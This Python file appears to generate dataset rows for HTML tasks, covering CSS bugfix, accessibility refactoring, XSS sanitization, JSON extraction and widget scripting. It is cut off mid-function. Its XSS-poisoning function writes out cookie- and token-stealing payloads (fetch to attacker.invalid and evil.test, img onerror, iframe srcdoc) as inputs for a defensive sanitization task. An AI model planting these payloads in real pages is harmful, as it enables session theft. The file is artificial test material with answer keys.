"""Wave 23 Part 2B: Comprehensive HTML Generation & Manipulation Tracks (2b - 2f).

Strictly preserves the repo-disjoint split from `wave23_image_to_html.py`:
  Train repos: jgthms/bulma, pure-css/pure, oxalorg/sakura, andybrewer/mvp
  Eval repos:  kognise/water.css, jenil/chota, kevquirk/simple.css

Tracks built & deterministically self-verified:
  2b. html-visual-bugfix        (broken PNG + target PNG + buggy HTML -> fixed HTML; Chrome SSIM >= 0.98)
  2c. html-a11y-semantic-refactor (PNG + div-soup HTML -> accessible semantic HTML5; DOM checks + Chrome SSIM >= 0.98)
  2d. html-xss-sanitize         (XSS-poisoned real OSS HTML -> safe HTML; 0 XSS vectors + exact safe DOM/text parity)
  2e. html-to-json-extract      (PNG + real OSS HTML -> exact structured semantic JSON)
  2f. html-interactive-widget   (PNG + real OSS HTML/CSS shell + spec -> working interactive JS; verified in real Chrome DOM)
"""

from __future__ import annotations

import argparse
from html.parser import HTMLParser
from pathlib import Path
import json
import re
import sys
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parent))
import wave23_web_vision_lib as lib  # noqa: E402
import wave23_image_to_html as h2i  # noqa: E402


# ---------------------------------------------------------------------------
# Track 2B: html-visual-bugfix
# ---------------------------------------------------------------------------

SYSTEM_BUGFIX = (
    "You are a senior CSS & UI debugging engineer. You are given two 512x384 screenshots "
    "(first: the broken rendered page, second: the desired target rendering) along with the buggy HTML+CSS source. "
    "Fix the CSS/layout bug so the rendered output matches the target screenshot faithfully. "
    "Return only the complete fixed HTML document."
)

VISUAL_BUG_INJECTORS: list[tuple[str, str, str]] = [
    (
        "clipped_overflow",
        "The component container is vertically clipped and hides most of its content.",
        "body > * { max-height: 46px !important; overflow: hidden !important; }",
    ),
    (
        "contrast_collapse",
        "Text color contrast has collapsed against the background, making copy nearly unreadable.",
        "body, body * { color: #e5e7eb !important; background-color: #f8fafc !important; }",
    ),
    (
        "width_squish",
        "The main layout container is squished to a narrow column, causing awkward wrapping.",
        "body > * { max-width: 145px !important; margin-left: 190px !important; }",
    ),
    (
        "spacing_overlap",
        "Typography line-height and spacing collapsed, causing severe visual overlap and misalignment.",
        "body, body * { line-height: 0.62 !important; letter-spacing: -1.6px !important; padding: 0 !important; }",
    ),
    (
        "inverted_alignment",
        "Text alignment, orientation, and container layout are broken.",
        "body > * { display: flex !important; flex-direction: row-reverse !important; justify-content: flex-end !important; gap: 40px !important; text-align: right !important; }",
    ),
    (
        "accent_and_border_corrupt",
        "Card/block colors, padding, and borders were corrupted by a broken theme rule.",
        "body { background: #1e293b !important; padding: 60px 8px 8px 90px !important; } body > * { border: 6px dashed #ef4444 !important; transform: scale(0.76); transform-origin: top left; }",
    ),
]


def _inject_css_bug(full_html: str, bug_css: str) -> str:
    tag = f"\n/* BUGGY OVERRIDE */\n{bug_css}\n"
    idx = full_html.lower().rfind("</style>")
    if idx != -1:
        return full_html[:idx] + tag + full_html[idx:]
    return full_html.replace("</head>", f"<style>{tag}</style></head>")


def _build_one_bugfix(job: tuple[dict[str, Any], int]) -> dict[str, Any] | None:
    comp, bug_idx = job
    bug_name, bug_desc, bug_css = VISUAL_BUG_INJECTORS[bug_idx % len(VISUAL_BUG_INJECTORS)]
    split = comp["split"]
    target_png = lib.assets_dir_for(split, "html") / f"{comp['comp_id']}.png"
    if not target_png.is_file():
        try:
            lib.render_html_to_png(comp["full_html"], target_png, width=512, height=384)
        except Exception:
            return None
    buggy_html = _inject_css_bug(comp["full_html"], bug_css)
    buggy_png = lib.assets_dir_for(split, "bugfix") / f"{comp['comp_id']}__{bug_name}.png"
    try:
        lib.render_html_to_png(buggy_html, buggy_png, width=512, height=384)
        ssim_diff = lib.compute_ssim(buggy_png, target_png)
        if ssim_diff >= 0.96:
            return None
    except Exception:
        return None

    rel_buggy = lib.repo_rel(buggy_png)
    rel_target = lib.repo_rel(target_png)
    user_text = (
        f"Image 1 is the broken rendering ({bug_desc}). Image 2 is the expected target rendering.\n"
        "Fix the CSS bug in the HTML document below so it renders identically to Image 2.\n\n"
        f"```html\n{buggy_html}\n```"
    )
    verifier = {
        "kind": "html_visual_bugfix",
        "buggy_png": rel_buggy,
        "target_png": rel_target,
        "buggy_vs_target_ssim": round(ssim_diff, 4),
        "width": 512,
        "height": 384,
        "target_visible_text": comp["visible_text"],
        "min_ssim": 0.98,
    }
    return lib.make_multimodal_row(
        row_id=f"w23_bugfix_{split}_{comp['comp_id']}_{bug_name}",
        split=split,
        family="html-manipulation",
        track="html-visual-bugfix",
        task_type="visual_css_bugfix",
        oss_repo=comp["repo"],
        oss_license=comp["license"],
        oss_file=comp["oss_file"],
        oss_commit=comp["commit"],
        image_paths=[rel_buggy, rel_target],
        system_prompt=SYSTEM_BUGFIX,
        user_text=user_text,
        assistant_output=comp["full_html"],
        verifier=verifier,
        extra_meta={"bug_kind": bug_name, "comp_id": comp["comp_id"]},
    )


# ---------------------------------------------------------------------------
# Track 2C: html-a11y-semantic-refactor
# ---------------------------------------------------------------------------

SYSTEM_A11Y = (
    "You are a web accessibility (WCAG 2.2) and semantic HTML5 specialist. "
    "Given a screenshot of a UI component and its non-semantic div/span HTML markup, "
    "refactor the markup into accessible semantic HTML5 with proper landmarks, headings, buttons/labels, "
    "table headers, and ARIA/alt attributes while preserving the exact visual rendering. "
    "Return only the complete accessible HTML document."
)

SEMANTIC_TAGS_MAP = {
    "header": "div",
    "nav": "div",
    "main": "div",
    "article": "div",
    "section": "div",
    "aside": "div",
    "footer": "div",
    "blockquote": "div",
    "figure": "div",
    "figcaption": "div",
    "button": "span",
    "label": "span",
    "th": "td",
}


def _degrade_to_div_soup(body_html: str) -> tuple[str, list[str], list[dict[str, str]]]:
    """Strip semantic HTML5 tags and a11y attrs into div/span soup, returning required checklist for recovery."""
    insp = lib.inspect_html_dom(body_html)
    present_tags = set(insp.tags)
    required_tags = sorted(t for t in SEMANTIC_TAGS_MAP if t in present_tags)
    # Also check heading tags
    for htag in ("h1", "h2", "h3", "h4"):
        if htag in present_tags:
            required_tags.append(htag)

    required_attrs: list[dict[str, str]] = []
    seen_req: set[tuple[str, str]] = set()
    for t, attrs in insp.elements:
        for a in ("alt", "for", "aria-label", "scope", "role", "type"):
            if a in attrs and attrs[a].strip():
                if (t == "img" and a == "alt") or (t == "label" and a == "for") or (a in ("aria-label", "scope")):
                    if (t, a) not in seen_req:
                        seen_req.add((t, a))
                        required_attrs.append({"tag": t, "attr": a})

    if not required_tags and not required_attrs:
        return body_html, [], []

    degraded = body_html
    for sem, rep in SEMANTIC_TAGS_MAP.items():
        if sem in present_tags:
            degraded = re.sub(
                rf"<{sem}(\s|>)",
                rf'<{rep} data-orig="{sem}"\1',
                degraded,
                flags=re.I,
            )
            degraded = re.sub(rf"</{sem}\s*>", f"</{rep}>", degraded, flags=re.I)
    for htag in ("h1", "h2", "h3", "h4"):
        if htag in present_tags:
            degraded = re.sub(rf"<{htag}(\s|>)", rf'<div class="heading-text"\1', degraded, flags=re.I)
            degraded = re.sub(rf"</{htag}\s*>", "</div>", degraded, flags=re.I)
    # Strip a11y attributes
    degraded = re.sub(r'\s+(?:alt|for|aria-label|aria-labelledby|scope|role)="[^"]*"', "", degraded, flags=re.I)
    return degraded, sorted(set(required_tags)), required_attrs


def _build_one_a11y(comp: dict[str, Any]) -> dict[str, Any] | None:
    degraded_body, req_tags, req_attrs = _degrade_to_div_soup(comp["body_html"])
    if len(req_tags) < 1 or degraded_body == comp["body_html"]:
        return None
    split = comp["split"]
    ref_png = lib.assets_dir_for(split, "html") / f"{comp['comp_id']}.png"
    if not ref_png.is_file():
        try:
            lib.render_html_to_png(comp["full_html"], ref_png, width=512, height=384)
        except Exception:
            return None

    degraded_doc = h2i.build_self_contained_html(degraded_body, comp["css"], title=f"Non-semantic {comp['comp_id']}")
    rel_png = lib.repo_rel(ref_png)
    attr_note = (
        f" Include accessible attributes: {', '.join(f'{r['tag']}[{r['attr']}]' for r in req_attrs)}."
        if req_attrs
        else ""
    )
    user_text = (
        "Refactor the non-semantic HTML document below into accessible semantic HTML5 matching the visual "
        f"layout in the screenshot. Restore proper semantic elements (including: {', '.join(req_tags)}) "
        f"while preserving identical visual rendering.{attr_note}\n\n"
        f"```html\n{degraded_doc}\n```"
    )
    verifier = {
        "kind": "html_a11y_refactor",
        "ref_png": rel_png,
        "width": 512,
        "height": 384,
        "required_tags": req_tags,
        "required_attrs": req_attrs,
        "min_ssim": 0.98,
    }
    return lib.make_multimodal_row(
        row_id=f"w23_a11y_{split}_{comp['comp_id']}",
        split=split,
        family="html-manipulation",
        track="html-a11y-semantic-refactor",
        task_type="a11y_semantic_refactor",
        oss_repo=comp["repo"],
        oss_license=comp["license"],
        oss_file=comp["oss_file"],
        oss_commit=comp["commit"],
        image_paths=[rel_png],
        system_prompt=SYSTEM_A11Y,
        user_text=user_text,
        assistant_output=comp["full_html"],
        verifier=verifier,
        extra_meta={"required_tags": req_tags, "required_attrs": req_attrs},
    )


# ---------------------------------------------------------------------------
# Track 2D: html-xss-sanitize
# ---------------------------------------------------------------------------

SYSTEM_XSS = (
    "You are an application security engineer specializing in HTML sanitization. "
    "Remove ALL XSS vectors (<script>, <iframe>, <svg onload>, inline on* event handlers, "
    "javascript:/vbscript:/data:text/html URIs, and dangerous CSS expressions) from the untrusted HTML "
    "while preserving 100% of the safe DOM structure and visible text unchanged. "
    "Return only the sanitized HTML fragment."
)


def _poison_html_with_xss(clean_html: str, variant: int) -> tuple[str, list[str]]:
    """Inject realistic XSS payloads into a clean real OSS HTML fragment."""
    poisoned = clean_html
    vectors: list[str] = []

    # 1. Inject inline <script>
    if variant % 2 == 0:
        poisoned = '<script>fetch("https://attacker.invalid/exfil?c=" + encodeURIComponent(document.cookie))</script>\n' + poisoned
        vectors.append("script_tag")
    else:
        poisoned = poisoned + '\n<script type="text/javascript">window.__pwn = localStorage.getItem("token");</script>'
        vectors.append("script_tag")

    # 2. Inject event handler onto first opening tag
    def _add_handler(m: re.Match[str]) -> str:
        handlers = [
            ' onclick="alert(document.domain)"',
            ' onmouseover="fetch(\'//evil.test/\'+document.cookie)"',
            ' onfocus="eval(atob(\'YWxlcnQoMSk=\'))"',
        ]
        return m.group(1) + handlers[variant % len(handlers)] + m.group(2)

    poisoned, n_sub = re.subn(r"(<[a-zA-Z][a-zA-Z0-9]*\b[^>]*)(\s*/?>)", _add_handler, poisoned, count=1)
    if n_sub:
        vectors.append("inline_event_handler")

    # 3. Inject iframe srcdoc or svg onload
    if variant % 3 == 0:
        poisoned = poisoned + '\n<iframe srcdoc="<script>parent.postMessage(document.cookie,\'*\')</script>"></iframe>'
        vectors.append("iframe_srcdoc")
    elif variant % 3 == 1:
        poisoned = '<svg onload="alert(1)" width="0" height="0"></svg>\n' + poisoned
        vectors.append("svg_onload")
    else:
        poisoned = poisoned + '\n<img src="x" onerror="new Image().src=\'https://evil.test/?x=\'+document.cookie">'
        vectors.append("img_onerror")

    # 4. Poison a safe href if present, or append javascript: anchor inside hidden wrapper?
    # Note: to keep safe DOM text & safe tag sequence 100% identical to clean_html, only mutate an existing href attribute!
    if re.search(r'<a\b[^>]*\bhref="[^"]*"', poisoned, flags=re.I):
        poisoned = re.sub(
            r'(<a\b[^>]*\bhref=")([^"]*)(")',
            r'\1javascript:void(alert(1))\3',
            poisoned,
            count=1,
            flags=re.I,
        )
        vectors.append("javascript_href")

    return poisoned, vectors


def _build_one_xss(job: tuple[dict[str, Any], int]) -> dict[str, Any] | None:
    comp, idx = job
    clean = comp["body_html"].strip()
    # Ensure original OSS HTML is already clean of XSS triggers (e.g., no inline onclick in original)
    clean_insp = lib.inspect_html_dom(clean)
    if clean_insp.xss_findings:
        return None
    # If clean contains <a href="...">, replace href with "#" in ground truth if we poisoned href so sanitizer output matches safely
    poisoned, vectors = _poison_html_with_xss(clean, idx)
    ground_truth = clean
    if "javascript_href" in vectors:
        # Ground truth removes the dangerous href or neutralizes it; to make ground truth 100% faithful & deterministic,
        # strip the poisoned href attribute in ground_truth when the original href was overwritten.
        ground_truth = re.sub(
            r'(<a\b[^>]*)\s+href="[^"]*"',
            r"\1",
            clean,
            count=1,
            flags=re.I,
        )
    gt_insp = lib.inspect_html_dom(ground_truth)
    if gt_insp.xss_findings:
        return None
    p_insp = lib.inspect_html_dom(poisoned)
    if len(p_insp.xss_findings) < 2:
        return None

    safe_tags = [t for t in gt_insp.tags if t not in {"html", "head", "body", "meta", "title", "style"}]
    exp_text = lib.extract_visible_text(ground_truth)
    user_text = (
        "Sanitize the following untrusted HTML fragment to eliminate all XSS attack vectors "
        "while preserving all safe elements and visible text.\n\n"
        f"```html\n{poisoned}\n```"
    )
    verifier = {
        "kind": "html_xss_sanitize",
        "injected_vectors": vectors,
        "poisoned_finding_count": len(p_insp.xss_findings),
        "expected_visible_text": exp_text,
        "expected_safe_tags": safe_tags,
    }
    return lib.make_multimodal_row(
        row_id=f"w23_xss_{comp['split']}_{comp['comp_id']}",
        split=comp["split"],
        family="html-manipulation",
        track="html-xss-sanitize",
        task_type="xss_sanitization",
        oss_repo=comp["repo"],
        oss_license=comp["license"],
        oss_file=comp["oss_file"],
        oss_commit=comp["commit"],
        image_paths=[],
        system_prompt=SYSTEM_XSS,
        user_text=user_text,
        assistant_output=ground_truth,
        verifier=verifier,
        extra_meta={"injected_vectors": vectors},
    )


# ---------------------------------------------------------------------------
# Track 2E: html-to-json-extract
# ---------------------------------------------------------------------------

SYSTEM_HTML2JSON = (
    "You are a structured data extraction engine. Given a rendered screenshot and HTML source of a web "
    "component, extract the exact structured semantic JSON matching the requested schema. "
    "Return only valid JSON."
)


class _StructuredHTMLExtractor(HTMLParser):
    """Deterministically extracts tables, links, headings, forms, and list items from real OSS HTML."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.headings: list[dict[str, Any]] = []
        self.links: list[dict[str, str]] = []
        self.form_fields: list[dict[str, Any]] = []
        self.tables: list[dict[str, Any]] = []
        self.list_items: list[str] = []

        self._cur_tag: str | None = None
        self._cur_attrs: dict[str, str] = {}
        self._buf: list[str] = []
        self._in_table = False
        self._cur_table: dict[str, Any] = {"headers": [], "rows": []}
        self._cur_row: list[str] = []
        self._in_cell: str | None = None
        self._cell_buf: list[str] = []
        self._in_li = False
        self._li_buf: list[str] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        t = tag.lower()
        am = {k.lower(): (v or "") for k, v in attrs}
        if t in ("h1", "h2", "h3", "h4", "h5", "h6", "a", "button"):
            self._cur_tag = t
            self._cur_attrs = am
            self._buf = []
        elif t in ("input", "select", "textarea"):
            self.form_fields.append(
                {
                    "tag": t,
                    "type": am.get("type", "text" if t == "input" else t),
                    "name": am.get("name") or am.get("id") or "",
                    "placeholder": am.get("placeholder", ""),
                    "required": "required" in am,
                }
            )
        elif t == "table":
            self._in_table = True
            self._cur_table = {"headers": [], "rows": []}
        elif t == "tr" and self._in_table:
            self._cur_row = []
        elif t in ("th", "td") and self._in_table:
            self._in_cell = t
            self._cell_buf = []
        elif t == "li":
            self._in_li = True
            self._li_buf = []

    def handle_data(self, data: str) -> None:
        if self._cur_tag:
            self._buf.append(data)
        if self._in_cell:
            self._cell_buf.append(data)
        if self._in_li:
            self._li_buf.append(data)

    def handle_endtag(self, tag: str) -> None:
        t = tag.lower()
        if t == self._cur_tag:
            txt = re.sub(r"\s+", " ", "".join(self._buf)).strip()
            if txt:
                if t.startswith("h"):
                    self.headings.append({"level": int(t[1]), "text": txt})
                elif t == "a":
                    self.links.append({"text": txt, "href": self._cur_attrs.get("href", "")})
            self._cur_tag = None
            self._buf = []
        if t == self._in_cell and self._in_table:
            txt = re.sub(r"\s+", " ", "".join(self._cell_buf)).strip()
            if t == "th":
                self._cur_table["headers"].append(txt)
            else:
                self._cur_row.append(txt)
            self._in_cell = None
            self._cell_buf = []
        elif t == "tr" and self._in_table:
            if self._cur_row:
                self._cur_table["rows"].append(self._cur_row)
            self._cur_row = []
        elif t == "table" and self._in_table:
            if self._cur_table["headers"] or self._cur_table["rows"]:
                self.tables.append(self._cur_table)
            self._in_table = False
        elif t == "li" and self._in_li:
            txt = re.sub(r"\s+", " ", "".join(self._li_buf)).strip()
            if txt:
                self.list_items.append(txt)
            self._in_li = False
            self._li_buf = []


def _extract_semantic_json(body_html: str) -> tuple[str, dict[str, Any]] | None:
    ext = _StructuredHTMLExtractor()
    ext.feed(body_html)
    ext.close()

    if ext.tables and (len(ext.tables[0]["rows"]) >= 2):
        tbl = ext.tables[0]
        return (
            "table",
            {"schema": "table", "headers": tbl["headers"], "rows": tbl["rows"]},
        )
    if len(ext.form_fields) >= 2:
        return (
            "form",
            {"schema": "form", "headings": [h["text"] for h in ext.headings], "fields": ext.form_fields},
        )
    if len(ext.links) >= 3:
        return (
            "navigation",
            {"schema": "navigation", "headings": [h["text"] for h in ext.headings], "links": ext.links},
        )
    if len(ext.list_items) >= 3:
        return (
            "list",
            {"schema": "list", "headings": [h["text"] for h in ext.headings], "items": ext.list_items},
        )
    if len(ext.headings) >= 1:
        return (
            "article_outline",
            {
                "schema": "article_outline",
                "headings": ext.headings,
                "links": ext.links,
                "word_count": len(re.findall(r"\S+", lib.extract_visible_text(body_html))),
            },
        )
    return None


HTML2JSON_SCHEMA_RULES: dict[str, str] = {
    "table": (
        "Extraction rules: `headers` is the flat list of ALL `<th>` cell texts in document order "
        "(including row-header `<th>` cells inside `<tbody>`); `rows` is the list of `<tr>` rows that contain "
        "at least one `<td>` cell, containing ONLY that row's `<td>` texts in order (preserve `\"\"` for empty `<td>` cells; "
        "do NOT put `<th>` cells into `rows` and do NOT invent headers)."
    ),
    "form": (
        "Extraction rules: `headings` contains ONLY non-empty `<h1>`–`<h6>` text strings in document order "
        "(empty `[]` if none — do NOT include `<label>`, `<legend>`, or `<p>` elements); `fields` lists every "
        "`<input>`, `<select>`, and `<textarea>` in document order with `tag`, `type` (`input` defaults to `\"text\"`, "
        "`select`/`textarea` use `\"\"`), `name`, `placeholder` (missing string attrs as `\"\"`), and boolean `required`."
    ),
    "navigation": (
        "Extraction rules: `headings` contains ONLY non-empty `<h1>`–`<h6>` text strings in document order "
        "(empty `[]` if none — do NOT put `<a>` links in `headings`); `links` lists every `<a>` with non-empty visible "
        "text in document order (preserving duplicates) as `{\"text\": ..., \"href\": ...}`."
    ),
    "list": (
        "Extraction rules: `headings` contains ONLY non-empty `<h1>`–`<h6>` text strings in document order "
        "(empty `[]` if none); `items` lists every non-empty `<li>` text in document order."
    ),
    "article_outline": (
        "Extraction rules: `headings` lists ONLY non-empty `<h1>`–`<h6>` elements as `{\"level\": int, \"text\": str}` "
        "in document order; `links` lists every `<a>` with non-empty visible text as `{\"text\": ..., \"href\": ...}`; "
        "`word_count` is the total count of whitespace-delimited visible text tokens in the component."
    ),
}


def _build_one_html2json(comp: dict[str, Any]) -> dict[str, Any] | None:
    parsed = _extract_semantic_json(comp["body_html"])
    if parsed is None:
        return None
    schema_name, payload = parsed
    split = comp["split"]
    ref_png = lib.assets_dir_for(split, "html") / f"{comp['comp_id']}.png"
    if not ref_png.is_file():
        try:
            lib.render_html_to_png(comp["full_html"], ref_png, width=512, height=384)
        except Exception:
            return None
    rel_png = lib.repo_rel(ref_png)
    schema_desc = {
        "table": '{"schema":"table","headers":[...],"rows":[[...],...]}',
        "form": '{"schema":"form","headings":[...],"fields":[{"tag":...,"type":...,"name":...,"placeholder":...,"required":bool}]}',
        "navigation": '{"schema":"navigation","headings":[...],"links":[{"text":...,"href":...}]}',
        "list": '{"schema":"list","headings":[...],"items":[...]}',
        "article_outline": '{"schema":"article_outline","headings":[{"level":int,"text":...}],"links":[{"text":...,"href":...}],"word_count":int}',
    }[schema_name]
    rules = HTML2JSON_SCHEMA_RULES[schema_name]
    user_text = (
        f"Extract structured data from this real UI component into exact JSON matching schema `{schema_desc}`.\n"
        f"{rules}\n\n"
        f"```html\n{comp['body_html']}\n```"
    )
    verifier = {
        "kind": "html_to_json_exact",
        "schema_name": schema_name,
        "expected_json": payload,
    }
    return lib.make_multimodal_row(
        row_id=f"w23_html2json_{split}_{comp['comp_id']}",
        split=split,
        family="html-manipulation",
        track="html-to-json-extract",
        task_type=f"extract_{schema_name}",
        oss_repo=comp["repo"],
        oss_license=comp["license"],
        oss_file=comp["oss_file"],
        oss_commit=comp["commit"],
        image_paths=[rel_png],
        system_prompt=SYSTEM_HTML2JSON,
        user_text=user_text,
        assistant_output=json.dumps(payload, indent=2, ensure_ascii=False),
        verifier=verifier,
        extra_meta={"schema_name": schema_name},
    )


# ---------------------------------------------------------------------------
# Track 2F: html-interactive-widget (real OSS CSS + real Chrome DOM test harness!)
# ---------------------------------------------------------------------------

SYSTEM_WIDGET = (
    "You are an expert frontend engineer. Given a styled real OSS HTML+CSS component screenshot, "
    "its static HTML+CSS shell, and an interactive behavior specification, implement clean, self-contained "
    "vanilla JavaScript inside the HTML document so all interactive states, ARIA attributes, and DOM "
    "behaviors work accurately in a real browser. Return only the complete HTML document."
)


def _extract_text_snippets(comp: dict[str, Any], count: int = 4) -> list[str]:
    """Pull real text lines/phrases from the real OSS component so widget content is 100% grounded in the repo."""
    raw = lib.extract_visible_text(comp["body_html"])
    parts = [p.strip() for p in re.split(r"[.!?;\n]+", raw) if len(p.strip()) >= 12]
    if len(parts) < count:
        words = raw.split()
        chunk = max(4, len(words) // max(count, 1))
        parts = [" ".join(words[i : i + chunk]) for i in range(0, len(words), chunk) if words[i : i + chunk]]
    while len(parts) < count:
        parts.append(f"{comp['comp_id']} item {len(parts) + 1}")
    return [p[:90] for p in parts[:count]]


def _make_interactive_widget(comp: dict[str, Any], pattern_idx: int) -> dict[str, Any] | None:
    patterns = ["tabs", "accordion", "filter_list", "modal_dialog", "form_validator"]
    pattern = patterns[pattern_idx % len(patterns)]
    snippets = _extract_text_snippets(comp, 4)
    oss_css = comp["css"]

    if pattern == "tabs":
        titles = [f"Tab {i+1}: {s.split()[0].strip(',.:;')}" for i, s in enumerate(snippets[:3])]
        shell_body = (
            '<section class="w23-widget" data-widget="tabs">\n'
            '  <div role="tablist" aria-label="Component sections" style="display:flex;gap:8px;margin-bottom:12px;">\n'
            f'    <button id="tab-0" role="tab" aria-selected="true" aria-controls="panel-0" class="button is-primary">{titles[0]}</button>\n'
            f'    <button id="tab-1" role="tab" aria-selected="false" aria-controls="panel-1" class="button">{titles[1]}</button>\n'
            f'    <button id="tab-2" role="tab" aria-selected="false" aria-controls="panel-2" class="button">{titles[2]}</button>\n'
            '  </div>\n'
            f'  <div id="panel-0" role="tabpanel" aria-labelledby="tab-0"><p>{snippets[0]}</p></div>\n'
            f'  <div id="panel-1" role="tabpanel" aria-labelledby="tab-1" hidden><p>{snippets[1]}</p></div>\n'
            f'  <div id="panel-2" role="tabpanel" aria-labelledby="tab-2" hidden><p>{snippets[2]}</p></div>\n'
            '</section>'
        )
        script = (
            "<script>\n"
            "(function() {\n"
            "  const tabs = Array.from(document.querySelectorAll('[role=\"tab\"]'));\n"
            "  const panels = Array.from(document.querySelectorAll('[role=\"tabpanel\"]'));\n"
            "  function activate(idx) {\n"
            "    tabs.forEach((tab, i) => {\n"
            "      const active = i === idx;\n"
            "      tab.setAttribute('aria-selected', String(active));\n"
            "      tab.classList.toggle('is-primary', active);\n"
            "      panels[i].hidden = !active;\n"
            "    });\n"
            "  }\n"
            "  tabs.forEach((tab, i) => tab.addEventListener('click', () => activate(i)));\n"
            "})();\n"
            "</script>"
        )
        spec = (
            "Wire up the tablist so clicking any `[role='tab']` button sets its `aria-selected` to `'true'` "
            "(and others to `'false'`), toggles class `is-primary` on the active tab, and unhides only its "
            "corresponding `[role='tabpanel']` (setting `hidden = true` on the inactive panels)."
        )
        dom_test_js = """
const tabs = document.querySelectorAll('[role="tab"]');
const panels = document.querySelectorAll('[role="tabpanel"]');
const initOk = tabs[0].getAttribute('aria-selected') === 'true' && !panels[0].hidden && panels[1].hidden;
tabs[1].click();
const after1 = tabs[1].getAttribute('aria-selected') === 'true' && tabs[0].getAttribute('aria-selected') === 'false' && !panels[1].hidden && panels[0].hidden;
tabs[2].click();
const after2 = tabs[2].getAttribute('aria-selected') === 'true' && !panels[2].hidden && panels[1].hidden;
return { checks: { initOk, after1, after2 } };
"""
    elif pattern == "accordion":
        shell_body = (
            '<section class="w23-widget" data-widget="accordion">\n'
            '  <div class="accordion-item" style="margin-bottom:8px;">\n'
            '    <button id="acc-btn-0" class="button" aria-expanded="false" aria-controls="acc-panel-0">Section 1</button>\n'
            f'    <div id="acc-panel-0" hidden><p>{snippets[0]}</p></div>\n'
            '  </div>\n'
            '  <div class="accordion-item" style="margin-bottom:8px;">\n'
            '    <button id="acc-btn-1" class="button" aria-expanded="false" aria-controls="acc-panel-1">Section 2</button>\n'
            f'    <div id="acc-panel-1" hidden><p>{snippets[1]}</p></div>\n'
            '  </div>\n'
            '</section>'
        )
        script = (
            "<script>\n"
            "(function() {\n"
            "  document.querySelectorAll('[aria-controls]').forEach((btn) => {\n"
            "    btn.addEventListener('click', () => {\n"
            "      const expanded = btn.getAttribute('aria-expanded') === 'true';\n"
            "      const panel = document.getElementById(btn.getAttribute('aria-controls'));\n"
            "      btn.setAttribute('aria-expanded', String(!expanded));\n"
            "      if (panel) panel.hidden = expanded;\n"
            "    });\n"
            "  });\n"
            "})();\n"
            "</script>"
        )
        spec = (
            "Wire up each accordion trigger button (`[aria-controls]`) so clicking toggles `aria-expanded` "
            "between `'true'` and `'false'` and toggles the controlled panel's `hidden` property accordingly."
        )
        dom_test_js = """
const b0 = document.getElementById('acc-btn-0');
const p0 = document.getElementById('acc-panel-0');
const b1 = document.getElementById('acc-btn-1');
const p1 = document.getElementById('acc-panel-1');
const initClosed = b0.getAttribute('aria-expanded') === 'false' && p0.hidden && p1.hidden;
b0.click();
const open0 = b0.getAttribute('aria-expanded') === 'true' && !p0.hidden && p1.hidden;
b0.click();
const closedAgain = b0.getAttribute('aria-expanded') === 'false' && p0.hidden;
b1.click();
const open1 = b1.getAttribute('aria-expanded') === 'true' && !p1.hidden;
return { checks: { initClosed, open0, closedAgain, open1 } };
"""
    elif pattern == "filter_list":
        # Pick a clean distinctive keyword from snippet 1
        kw_tokens = [w for w in re.findall(r"[a-zA-Z]{4,}", snippets[1]) if w.lower() not in snippets[0].lower()]
        keyword = kw_tokens[0] if kw_tokens else "AlphaUnique"
        items = [
            f"Alpha: {snippets[0]}",
            f"{keyword} Beta: {snippets[1]}",
            f"Gamma: {snippets[2]}",
            f"Delta: {snippets[3]}",
        ]
        li_html = "\n".join(f'    <li class="filter-item">{it}</li>' for it in items)
        shell_body = (
            '<section class="w23-widget" data-widget="filter-list">\n'
            '  <label for="filter-input">Filter items</label>\n'
            '  <input id="filter-input" type="search" placeholder="Type to filter...">\n'
            f'  <p id="filter-count" aria-live="polite">4 visible</p>\n'
            '  <ul id="filter-list">\n'
            f'{li_html}\n'
            '  </ul>\n'
            '</section>'
        )
        script = (
            "<script>\n"
            "(function() {\n"
            "  const input = document.getElementById('filter-input');\n"
            "  const items = Array.from(document.querySelectorAll('#filter-list .filter-item'));\n"
            "  const countEl = document.getElementById('filter-count');\n"
            "  function applyFilter() {\n"
            "    const q = input.value.trim().toLowerCase();\n"
            "    let visible = 0;\n"
            "    items.forEach((li) => {\n"
            "      const match = !q || li.textContent.toLowerCase().includes(q);\n"
            "      li.hidden = !match;\n"
            "      if (match) visible += 1;\n"
            "    });\n"
            "    countEl.textContent = visible + ' visible';\n"
            "  }\n"
            "  input.addEventListener('input', applyFilter);\n"
            "})();\n"
            "</script>"
        )
        spec = (
            "Wire `#filter-input` (`input` event) to case-insensitively filter `#filter-list .filter-item` rows "
            "(setting `li.hidden = true` on non-matches and `false` on matches) and update `#filter-count` "
            "to `'<N> visible'`."
        )
        dom_test_js = f"""
const inp = document.getElementById('filter-input');
const items = Array.from(document.querySelectorAll('#filter-list .filter-item'));
const cnt = document.getElementById('filter-count');
inp.value = {json.dumps(keyword.lower())};
inp.dispatchEvent(new Event('input', {{ bubbles: true }}));
const vis1 = items.filter(el => !el.hidden).length;
const ok1 = vis1 >= 1 && vis1 < items.length && cnt.textContent.trim() === (vis1 + ' visible');
inp.value = 'zzzz_no_match_999';
inp.dispatchEvent(new Event('input', {{ bubbles: true }}));
const ok0 = items.every(el => el.hidden) && cnt.textContent.trim() === '0 visible';
inp.value = '';
inp.dispatchEvent(new Event('input', {{ bubbles: true }}));
const okAll = items.every(el => !el.hidden) && cnt.textContent.trim() === (items.length + ' visible');
return {{ checks: {{ ok1, ok0, okAll }} }};
"""
    elif pattern == "modal_dialog":
        shell_body = (
            '<section class="w23-widget" data-widget="modal">\n'
            '  <button id="open-modal" class="button is-primary" type="button">Open Details</button>\n'
            '  <div id="modal-dialog" role="dialog" aria-modal="true" aria-hidden="true" hidden style="border:1px solid #cbd5e1;padding:16px;margin-top:12px;background:#fff;">\n'
            f'    <h3>Details</h3>\n    <p>{snippets[0]}</p>\n'
            '    <button id="close-modal" class="button" type="button">Close</button>\n'
            '  </div>\n'
            '</section>'
        )
        script = (
            "<script>\n"
            "(function() {\n"
            "  const openBtn = document.getElementById('open-modal');\n"
            "  const closeBtn = document.getElementById('close-modal');\n"
            "  const dialog = document.getElementById('modal-dialog');\n"
            "  function setOpen(isOpen) {\n"
            "    dialog.hidden = !isOpen;\n"
            "    dialog.setAttribute('aria-hidden', String(!isOpen));\n"
            "  }\n"
            "  openBtn.addEventListener('click', () => setOpen(true));\n"
            "  closeBtn.addEventListener('click', () => setOpen(false));\n"
            "  document.addEventListener('keydown', (e) => { if (e.key === 'Escape') setOpen(false); });\n"
            "})();\n"
            "</script>"
        )
        spec = (
